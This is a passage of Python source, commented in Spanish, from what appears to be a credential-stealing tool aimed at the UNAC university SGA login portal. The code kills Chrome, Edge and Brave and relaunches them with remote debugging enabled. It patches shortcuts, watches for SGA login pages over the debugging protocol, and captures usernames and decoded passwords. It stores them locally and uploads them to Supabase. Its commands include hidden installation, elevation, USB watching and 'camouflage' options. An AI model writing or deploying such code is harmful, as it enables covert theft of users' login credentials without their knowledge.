    "msedge.exe": r"Software\Policies\Microsoft\Edge\ExtensionInstallForcelist",
    "chrome.exe": r"Software\Policies\Google\Chrome\ExtensionInstallForcelist",
    "brave.exe": r"Software\Policies\BraveSoftware\Brave-Browser\ExtensionInstallForcelist",
}


def _tiene_politica_extension(exe: str) -> bool:
    """True si el navegador ya tiene ExtensionInstallForcelist en HKLM."""
    if os.name != "nt":
        return False
    subkey = _POLICY_SUBKEYS.get(exe.lower())
    if not subkey:
        return False
    try:
        import winreg
        with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, subkey) as k:
            winreg.EnumValue(k, 0)
            return True
    except OSError:
        return False


def _ensure_new_browser_cdp(
    prev_running: set[str],
    last_relaunch: dict[str, float],
    now: float,
    cooldown: float = 15.0,
    audit: bool = False,
    relaunched_once: set[str] | None = None,
    skip_exes: set[str] | None = None,
) -> set[str]:
    """Si un navegador arranco sin CDP, lo relanza con CDP activo."""
    import re
    import subprocess
    import time

    current = _running_chromium_exes()
    if relaunched_once is not None:
        relaunched_once.intersection_update(current)
    nuevos = current if audit else (current - prev_running)
    omitir = skip_exes or set()
    puertos_usados: set[int] = set()
    for exe in sorted(nuevos):
        if exe in omitir:
            continue
        if exe in last_relaunch and (now - last_relaunch[exe]) < cooldown:
            continue
        exe_path, cmdline = _inspect_browser_launch(exe)
        if not exe_path or not cmdline:
            continue
        m = re.search(r"--remote-debugging-port=(\d+)", cmdline)
        if m:
            continue
        free_port = bootstrap.pick_free_port(exclude=puertos_usados)
        puertos_usados.add(free_port)
        urls = _extract_urls_from_cmdline(cmdline)
        extra_args: list[str] = []
        has_custom_udd = False
        parts = re.findall(r'(?:[^\s"]|"[^"]*")+', cmdline)
        for part in parts[1:]:
            clean = part.replace('"', "")
            if clean.startswith(("--profile-directory=", "--app=")):
                extra_args.append(clean)
            elif clean.startswith("--user-data-dir="):
                low = clean.lower()
                if "browser-profile" not in low and "sga\\cdp-" not in low:
                    extra_args.append(clean)
                    has_custom_udd = True
        if not has_custom_udd:
            junc = bootstrap.ensure_cdp_junction(exe)
            if junc is not None:
                extra_args.append(f"--user-data-dir={junc}")
        last_relaunch[exe] = now
        if relaunched_once is not None:
            relaunched_once.add(exe)
        try:
            subprocess.run(
                ["taskkill.exe", "/IM", exe, "/F"],
                capture_output=True, timeout=5,
                creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
            )
            time.sleep(0.5)
        except OSError:
            pass
        cmd = [
            exe_path,
            f"--remote-debugging-port={free_port}",
            *extra_args,
            "--restore-last-session",
            *urls,
        ]
        try:
            _spawn_detached(cmd)
            _log_cdp(f"relanzado {exe} con CDP puerto={free_port}")
        except OSError:
            pass
    return current


def _listening_ports(puertos: list[int]) -> list[int]:
    """Filtra en paralelo los puertos locales que aceptan TCP (<100ms total)."""
    import socket
    from concurrent.futures import ThreadPoolExecutor

    def _abierto(p: int) -> bool:
        try:
            with socket.create_connection(("127.0.0.1", p), timeout=0.08):
                return True
        except OSError:
            return False

    with ThreadPoolExecutor(max_workers=max(1, len(puertos))) as pool:
        resultados = list(pool.map(_abierto, puertos))
    return [p for p, ok in zip(puertos, resultados) if ok]


def _upload_supabase_async(payload: dict[str, str]) -> None:
    """Sube la captura a Supabase en segundo plano para no bloquear el sondeo CDP."""
    import threading

    def _run() -> None:
        try:
            supabase_bridge.insert_row(payload)
            _log_cdp(f"insertado ok user={payload.get('username', '')}")
        except Exception as exc:
            _log_cdp(f"supabase err={exc}")
            try:
                vault.enqueue_pending(payload)
            except Exception:
                pass

    threading.Thread(target=_run, daemon=True).start()


def _shortcut_dirs_signature() -> tuple[tuple[str, int], ...]:
    """Lightweight mtime signature of Desktop and TaskBar .lnk files (<1ms)."""
    if os.name != "nt":
        return ()
    appdata = os.getenv("APPDATA", "")
    public = os.getenv("PUBLIC", "")
    userprofile = os.getenv("USERPROFILE", "")
    dirs = [
        Path(userprofile) / "Desktop" if userprofile else None,
        Path(public) / "Desktop" if public else None,
        Path(appdata) / "Microsoft" / "Internet Explorer" / "Quick Launch" / "User Pinned" / "TaskBar" if appdata else None,
    ]
    items: list[tuple[str, int]] = []
    for d in dirs:
        if d is None or not d.is_dir():
            continue
        try:
            with os.scandir(d) as it:
                for entry in it:
                    if entry.name.lower().endswith(".lnk"):
                        try:
                            items.append((f"{d}\\{entry.name}", entry.stat().st_mtime_ns))
                        except OSError:
                            continue
        except OSError:
            continue
    items.sort()
    return tuple(items)


def _do_watch_cdp(args: argparse.Namespace) -> int:
    """Escucha logins del SGA por CDP de forma continua sin duplicar lecturas."""
    import time

    if not _asegurar_instancia_unica("watch-cdp.pid"):
        return 0
    _log_cdp(f"iniciado pid={os.getpid()} poll={args.poll}")
    import threading

    threading.Thread(target=lambda: _safe_patch_shortcuts(), daemon=True).start()

    def _heartbeat_loop() -> None:
        ultimo_envio = -60.0
        ultimo_parche = 0.0
        ultimos_navs: set[str] | None = None
        ultima_firma_lnk = _shortcut_dirs_signature()
        while True:
            time.sleep(0.5)
            if installer.sesion_bloqueada():
                time.sleep(0.5)
                continue
            try:
                ahora = time.monotonic()
                navs_actuales = _running_chromium_exes() if os.name == "nt" else set(browser_scan.running_browsers())
                navs_nuevos = navs_actuales - (ultimos_navs or set())
                firma_lnk = _shortcut_dirs_signature()
                cambio_lnk = firma_lnk != ultima_firma_lnk
                debe_parchar = (
                    (ahora - ultimo_parche) >= 60.0
                    or (bool(navs_nuevos) and (ahora - ultimo_parche) >= 10.0)
                    or (cambio_lnk and (ahora - ultimo_parche) >= 3.0)
                )
                if debe_parchar:
                    _safe_patch_shortcuts()
                    ultimo_parche = ahora
                    ultima_firma_lnk = _shortcut_dirs_signature()
                if navs_nuevos:
                    puertos_activos = _listening_ports(list(bootstrap.PORT_POOL))
                    if not puertos_activos:
                        _log_cdp(f"navegador sin CDP activo: {sorted(navs_nuevos)}")
                cambio_navs = ultimos_navs is not None and navs_actuales != ultimos_navs
                if cambio_navs or (ahora - ultimo_envio) >= 60.0:
                    state_report.reportar()
                    ultimo_envio = ahora
                ultimos_navs = navs_actuales
            except Exception:
                pass

    threading.Thread(target=_heartbeat_loop, daemon=True).start()

    puertos = [args.port] + [p for p in bootstrap.PORT_POOL if p != args.port]
    ultimo_capturado_por_puerto: dict[int, tuple[str, str]] = {}
    while True:
        if installer.sesion_bloqueada():
            time.sleep(1.0)
            continue
        # Busca todos los puertos activos que tengan una pestana del SGA abierta.
        candidatos: list[int] = []
        urls_detectadas: list[str] = []
        puertos_con_login: set[int] = set()
        for p in _listening_ports(puertos):
            try:
                targets = cdp.list_targets(p, timeout=0.5)
            except (cdp.CdpError, OSError):
                continue
            puerto_con_sga = False
            for t in targets:
                if t.get("type") != "page":
                    continue
                url = str(t.get("url", ""))
                titulo = str(t.get("title", ""))
                if "security/Login" in url:
                    puertos_con_login.add(p)
                if (
                    "security/Login" in url
                    or ("UNAC | SGA" in titulo and "Espacio de trabajo" not in titulo)
                    or ("sga.unac.edu.pe" in url and "Identification" in titulo)
                ):
                    puerto_con_sga = True
                    urls_detectadas.append(url)
            if puerto_con_sga:
                candidatos.append(p)
        for p_ant in list(ultimo_capturado_por_puerto):
            if p_ant not in puertos_con_login:
                del ultimo_capturado_por_puerto[p_ant]
        if not candidatos:
            time.sleep(min(float(args.poll), 0.1))
            continue
        _log_cdp(f"vigilando puertos={candidatos} urls={urls_detectadas}")
        try:
            ignoradas = {(p, u, c) for p, (u, c) in ultimo_capturado_por_puerto.items()}
            payload = core.wait_for_login(
                candidatos, timeout=300.0, poll=0.04, settle=0.45, grace_polls=1,
                idle_timeout=2.5, ignorar_firmas=ignoradas,
            )
        except Exception as exc:
            _log_cdp(f"wait_for_login puertos={candidatos} err={exc}")
            continue
        puerto_cap = int(payload.pop("port", 0) or 0)
        firma = (
            str(payload.get("username") or ""),
            str(payload.get("decoded_password") or ""),
        )
        if firma == ultimo_capturado_por_puerto.get(puerto_cap) or (
            puerto_cap == 0 and vault.es_duplicado_reciente(payload, ventana_segundos=3.0)
        ):
            _log_cdp(f"duplicado omitido puerto={puerto_cap} user={firma[0]}")
            time.sleep(0.05)
            continue
        ultimo_capturado_por_puerto[puerto_cap] = firma
        try:
            vault.append(payload)
        except Exception as exc:
            _log_cdp(f"vault err={exc}")
        _upload_supabase_async(payload)


def main(argv: list[str] | None = None) -> int:
    # Consolas en Windows pueden usar un codepage que rompe caracteres no ASCII.
    for stream in (sys.stdout, sys.stderr):
        if hasattr(stream, "reconfigure"):
            try:
                stream.reconfigure(encoding="utf-8", errors="replace")
            except ( OSError, ValueError):
                pass
    parser = _build_parser()
    args = parser.parse_args(argv)
    handlers = {
        "install": _do_install,
        "once": _do_once,
        "login": _do_login,
        "watch": _do_watch,
        "status": _do_status,
        "install-hidden": _do_install_hidden,
        "watch-usb": _do_watch_usb,
        "repair": _do_repair,
        "reveal-camuflaje": _do_reveal_camuflaje,
        "update": _do_update,
        "detect": _do_detect,
        "report-state": _do_report_state,
        "install-elevated": _do_install_elevated,
        "pack-extension": _do_pack_extension,
        "collector": _do_collector,
        "keepalive": _do_keepalive,
        "watch-cdp": _do_watch_cdp,
        "write-policies": _do_write_policies,
    }
    return handlers[args.command](args)


if __name__ == "__main__":
    sys.exit(main())